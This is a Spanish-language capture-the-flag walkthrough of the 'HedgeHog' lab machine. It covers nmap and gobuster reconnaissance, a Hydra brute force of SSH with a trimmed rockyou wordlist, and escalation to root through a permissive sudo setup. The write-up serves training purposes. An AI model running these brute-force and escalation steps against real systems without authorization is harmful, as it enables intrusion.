# HedgeHog

Dificulta&#x64;**:** Muy fácil\
IP objetiv&#x6F;**:** `172.17.0.2`

***

### Reconocimiento

Primero verificamos conectividad con la máquina objetivo:

```bash
ping -c 1 172.17.0.2
```

Realizamos un escaneo completo de puertos con Nmap:

```bash
sudo nmap -p- -sS --min-rate 1000 -vvv -n -Pn 172.17.0.2 -oG allPorts
```

Resultado relevante:

```
PORT   STATE SERVICE
22/tcp open  ssh
80/tcp open  http
```

Después enumeramos versiones y servicios:

```bash
sudo nmap -p22,80 -sCV 172.17.0.2 -o targeted
```

Hallazgos:

| Puerto | Servicio | Versión                          |
| ------ | -------- | -------------------------------- |
| 22/tcp | SSH      | OpenSSH 9.6p1 Ubuntu 3ubuntu13.5 |
| 80/tcp | HTTP     | Apache httpd 2.4.58 (Ubuntu)     |

Buscamos exploits públicos para las versiones encontradas, sin resultados:

```bash
searchsploit OpenSSH 9.6p1
searchsploit 3ubuntu13.5
searchsploit Apache/2.4.58
```

Enumeramos directorios web con Gobuster:

```bash
gobuster dir -u http://172.17.0.2 -w /usr/share/wordlists/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-big.txt
```

Solo se encontró:

```
server-status        (Status: 403) [Size: 275]
```

Al revisar la página web, esta únicamente mostraba el texto:

```
tails
```

Eso sugería que `tails` podría ser un nombre de usuario válido. Fue una pista simple, prácticamente una casualidad.

***

### Explotación

Con la pista de tail, preparamos un diccionario basado en `rockyou.txt`:

```bash
tail -n 1000 /usr/share/wordlists/seclists/Passwords/Leaked-Databases/rockyou.txt > rockU.txt
```

Lanzamos un ataque de fuerza bruta contra SSH con Hydra, usando el usuario `tails`:

```bash
hydra -l tails -P rockU.txt ssh://172.17.0.2 -t 16
```

Hydra encontró credenciales válidas:

```
[22][ssh] host: 172.17.0.2   login: tails   password: 3117548331
```

Nos conectamos por SSH:

```bash
ssh tails@172.17.0.2
```

Contraseña:

```
3117548331
```

***

### Escalada de privilegios

Una vez dentro como `tails`, enumeramos el sistema:

```bash
whoami
id
groups
sudo -l
```

Resultado importante:

```
User tails may run the following commands on 2df8fde0ef7a:
    (sonic) NOPASSWD: ALL
```

Esto indica que `tails` puede ejecutar cualquier comando como el usuario `sonic` sin contraseña.

Cambiamos al usuario `sonic`:

```bash
sudo -u sonic /bin/bash
```

Verificamos identidad y grupos:

```bash
id
```

Resultado:

```
uid=1001(sonic) gid=1001(sonic) groups=1001(sonic),27(sudo)
```

El usuario `sonic` pertenece al grupo `sudo`, por lo que podemos escalar a root:

```bash
sudo su
```

Comprobamos:

```bash
whoami
```

Resultado:

```
root
```

***

### Resumen

* Acceso inicial por SSH: `tails:3117548331`
* La pista del usuario salió de la web, que solo mostraba el texto `tails`.
* Escalada: `tails` → `sonic` → `root`
* La mala configuración de `sudo` permitió pasar a `sonic` sin contraseña y, al estar en el grupo `sudo`, obtener root.

